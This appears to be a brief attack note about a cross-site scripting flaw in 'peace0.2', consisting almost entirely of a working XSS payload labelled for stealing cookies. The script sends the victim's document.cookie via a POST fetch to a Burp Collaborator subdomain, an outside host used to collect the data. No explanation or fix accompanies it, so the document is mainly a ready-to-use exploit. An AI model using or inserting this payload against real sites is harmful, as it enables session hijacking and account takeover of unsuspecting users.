# XSS in peace0.2

stealing cookies with it ::

<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
method: 'POST',
mode: 'no-cors',
body:document.cookie
});
</script>

---
